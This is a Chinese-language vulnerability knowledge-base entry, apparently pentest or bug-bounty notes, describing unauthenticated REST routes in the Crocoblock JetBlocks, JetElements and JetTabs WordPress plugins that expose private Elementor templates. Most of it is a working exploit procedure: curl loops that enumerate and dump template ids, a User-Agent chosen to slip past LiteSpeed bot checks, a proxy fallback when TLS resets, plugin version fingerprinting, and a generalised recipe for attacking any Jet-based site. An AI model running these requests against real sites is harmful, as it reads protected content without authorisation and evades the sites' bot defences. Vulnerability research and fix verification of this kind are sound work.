# Crocoblock JetBlocks / JetElements / JetTabs `elementor-template`：私有 Elementor 模板的多个未鉴权出口

> 与 `kb#1135`（JetMenu `get-blocks-template-content` / `get-elementor-template-content`）是**同一读原语的姊妹条目**。
> 本条覆盖的是另外三个插件命名空间；两者合起来说明：Crocoblock 系站点同一份 `elementor_library` 模板通常有 **5 条**匿名可读路由。
> 排面时按「命名空间全家桶」逐个打，只测一个然后判「已修复」是错误结论。

## 一、一句话结论

`GET /wp-json/jet-blocks-api/v1/elementor-template?id={id}`
`GET /wp-json/jet-elements-api/v1/elementor-template?id={id}`
`GET /wp-json/jet-tabs-api/v1/elementor-template?id={id}`

三条路由均**无权限回调**：匿名、零 Cookie、零 nonce，按 id 即返回私有 `elementor_library` 模板的完整 Elementor 内容
（响应体：`{"template_content":"<style>…</style>…","template_scripts":[],"template_styles":[]}`）。
同一 id 经核心 REST `/wp-json/wp/v2/elementor_library/{id}` 明确 `401 rest_forbidden` —— 证明对象本受保护，放行是权限缺失。

## 二、前置条件

1. WordPress + Elementor，且装了 Crocoblock JetBlocks / JetElements / JetTabs 任一或全部（命名空间可枚举，见步骤 0）。
2. **零账号、零 Cookie、零 nonce**，无需登录。
3. **UA 必须是 `curl/8.18.0`**：Chrome UA / 空 UA 会触发 LiteSpeed Bot Verification，任意路径 403 + 1686B 挑战页（假阴性头号来源）。
4. 串行、只读、请求间留间隔（≥2s）；直连可能 TLS RST，此时走平台出口代理回落，不要判成「路由不存在」。
5. 需要一个 `elementor_library` 的 post id；id 集可匿名枚举（`/wp/v2/search?subtype=elementor_library`）。

## 三、复现步骤（真实请求 / 真实回显形态）

```bash
T='https://<target>'
UA='curl/8.18.0'
C=(--noproxy '*' -sk -m 30 -A "$UA")
```

### 步骤 0 —— 探命名空间是否注册（三个都探，不要只探一个）

```bash
for ns in jet-blocks-api/v1 jet-elements-api/v1 jet-tabs-api/v1; do
  printf '%-22s ' "$ns"
  curl "${C[@]}" "$T/wp-json/$ns" -o "ns_$(echo $ns|tr / _).json" -w '%{http_code} %{size_download}\n'
  sleep 2
done
# 命中：200 + routes 里出现 /elementor-template（args: id）
# 未装/未注册：404 + 114B {"code":"rest_no_route",...}
```

### 步骤 1 —— 阴性基线：核心 REST 对同一对象明确拒绝

```bash
curl "${C[@]}" "$T/wp-json/wp/v2/elementor_library/14506" -w '\n[%{http_code} %{size_download}]\n'
# 必须看到：401 / 98B
# {"code":"rest_forbidden","message":"Sorry, you are not allowed to do that.","data":{"status":401}}
# 若这里返回 200，说明模板本来就是公开的，本漏洞不成立。
```

### 步骤 2 —— 主判据：三命名空间同 id 打点

```bash
for ns in jet-blocks-api/v1 jet-elements-api/v1 jet-tabs-api/v1; do
  printf '%-22s ' "$ns"
  curl "${C[@]}" "$T/wp-json/$ns/elementor-template?id=14506" \
    -o "tpl_$(echo $ns|tr / _)_14506.json" -w '%{http_code} %{size_download}\n'
  sleep 2
done
# 期望：三条全 200，body 均含非空 "template_content"
```

### 步骤 3 —— 批量 id 矩阵（同时验证「不是单点偶发」）

```bash
for id in 24 5082 4823 13752 14506; do
  for ns in jet-blocks-api/v1 jet-elements-api/v1 jet-tabs-api/v1; do
    printf '%-7s %-22s ' "$id" "$ns"
    curl "${C[@]}" "$T/wp-json/$ns/elementor-template?id=$id" \
      -o "tpl_${ns//\//_}_$id.json" -w '%{http_code} %{size_download}\n'
    sleep 2
  done
done
# 实测形态（供比对量级判断是否被边缘层改写）：
#   id=24    : jet-blocks 200/151108B | jet-elements 200/151110B | jet-tabs 200/56B（{"success","data"} 空体，实现差异）
#   id=5082  : 200/38526B | 200/38536B | 200/38246B
#   id=4823  : 200/38220B | 200/38228B | 200/37968B
#   id=13752 : 200/138185B | 200/138187B | 200/137820B
#   id=14506 : 200/7360B | 200/7362B | 200/7139B
```

### 步骤 4 —— 边界（不夸大）

```bash
for id in 9599 8354 16074 19229; do
  printf '%-8s ' "$id"
  curl "${C[@]}" "$T/wp-json/jet-blocks-api/v1/elementor-template?id=$id" -w '%{http_code} %{size_download}\n'
  sleep 2
done
# 实测：全部 200 / 66B  {"template_content":"","template_scripts":[],"template_styles":[]}
# 说明：handler 只对带 Elementor 文档的 post 出内容，不是「任意 post 通读」，更不是订单/PII 读取。
# 注意 id=20562（WooCommerce 订单）会 500 / 2628B 通用 critical error 页，不回吐路径，不计信息泄露。
```

### 步骤 5 —— 阴性基线：随机命名空间（排除边缘兜底伪造 200）

```bash
curl "${C[@]}" "$T/wp-json/gcf_none_<rand>/v1/elementor-template?id=14506" -w '\n[%{http_code} %{size_download}]\n'
# 期望：404 / 114B {"code":"rest_no_route"...}
```

### 步骤 6 —— 版本锚定（决定是否落在已知修复区间）

```bash
curl "${C[@]}" "$T/" | grep -oE "wp-content/plugins/jet-[a-z-]+/[^\"']+\?ver=[0-9.]+" | sort -u
# 实测锚点：
#  jet-blocks/assets/js/jet-blocks.min.js?ver=1.3.16
#  jet-elements/assets/js/jet-elements.min.js?ver=2.7.2.1
#  jet-tabs/assets/js/jet-tabs-frontend.min.js?ver=2.2.6.2
#  jet-menu/assets/public/js/jet-menu-public-scripts.js?ver=2.4.7
```

## 四、判据表

| 观测 | 含义 |
|---|---|
| `/wp-json/{jet-blocks,elements,tabs}-api/v1` → 200 且 routes 含 `elementor-template` | 插件已装、路由已注册 |
| `/wp-json/wp/v2/elementor_library/{id}` → **401 / 98B rest_forbidden** | 对象受保护（阴性基线，必须做） |
| `{ns}/elementor-template?id={id}` → **200 + 非空 template_content** | 权限绕过成立 |
| 多 id 在多命名空间重复 200 | 不是单点偶发；同时说明修复面是多个插件 |
| 非 Elementor 文档 id → 200 / **66B 空壳** | 影响面边界：仅模板，不构成订单/PII 读取 |
| 随机命名空间 → 404 / 114B | 排除边缘层/兜底路由伪造 200 |
| 同 id 经 JetMenu 路由也能读到同一模板 | 同一读原语的又一出口，修复需覆盖全部命名空间 |

## 五、同批阴性（避免重复投入）

- `jet-smart-filters-api/v1/posts-list`（含 `post_type=product&post_status=private`）→ 401 / 98B；`/filters` → 401；`/plugin-settings` → 401；`/admin-mode-switch` → 401；随机路由 → 404 ⇒ **该面鉴权正确，别浪费时间**。
- `jet-blocks/jet-elements/jet-tabs/jet-woo-builder` 的 `/plugin-settings` POST `{}` → 401 / 98B（jet-smart-filters 为 400 rest_missing_callback_param，补参后 401）⇒ 写面未失守。
- `jet-popup` / `jet-blog` / `jet-tricks` 目录 404（随机 slug 亦 404）⇒ 未安装，相关 CVE 不适用。
- `jet-woo-builder` 实测 2.3.2.1，已高于其已知 CVE 区间（≤2.1.18 / ≤2.1.20 / ≤2.1.20.1）⇒ 版本已修复。

## 六、影响与边界

**已证实**
- 匿名零凭据读取私有 `elementor_library` 模板的完整 Elementor 内容（多 id × 三命名空间重复命中，36KB–151KB）。
- 与核心 REST 的 401 形成明确差分，且随机命名空间 404 排除兜底伪造。
- 与 JetMenu 的两个路由指向同一份模板数据 ⇒ 同一份数据至少 5 条匿名出口，**只封一条无效**。

**未证实 / 别夸大**
- 内容不含订单号、买家 PII、卡号、密钥；非 Elementor 文档一律 66B 空壳。
- 不能当「任意 post 通读」或「订单读取」报。
- 真实价值：私有 UI 模板（维护模式、支付问题、登录/注册弹窗、货币模板）的结构与文案可被批量读取，降低钓鱼页仿制与模板注入类后续验证的成本。

## 七、失败时的常见原因

1. **Chrome / 空 UA** → LiteSpeed Bot Verification 403 / 1686B，任意路径都一样。用 `-A 'curl/8.18.0'`，并打一个随机路径做对照。
2. **高频直连** → TLS RST，curl 回 `000 / 0B`。串行 + ≥2s，或按需走出口代理回落，别判成路由不存在。
3. **只测一个命名空间** → 其余插件未装或本就有洞都会被漏掉。三个命名空间必须逐个探路由表。
4. **拿非 Elementor 的 post id 打** → 66B 空壳，误判「已修复」。先用 `/wp/v2/search?subtype=elementor_library` 取真实模板 id。
5. **不做核心 REST 401 基线** → 无法区分「权限绕过」与「模板本来就公开」。
6. **把 `jet-tabs` 的 `{"success","data"}` 空体当成失败** → 该命名空间实现不同，以另两个命名空间与同 id 的主体为准。

## 八、泛化用法

任何 WordPress + Crocoblock Jet 系站点：

1. 从首页资源 `?ver=` 枚举已装 Jet 插件与版本；
2. 对 `jet-blocks-api/v1` / `jet-elements-api/v1` / `jet-tabs-api/v1` / `jet-menu-api/v2` 逐个拉路由表，找 `*elementor-template*` 类只读路由；
3. 统一用「核心 `/wp/v2/elementor_library/{id}` 401 + 插件路由 200 非空」做差分判据；
4. 修复验证必须全命名空间复测，任一残留即未修复。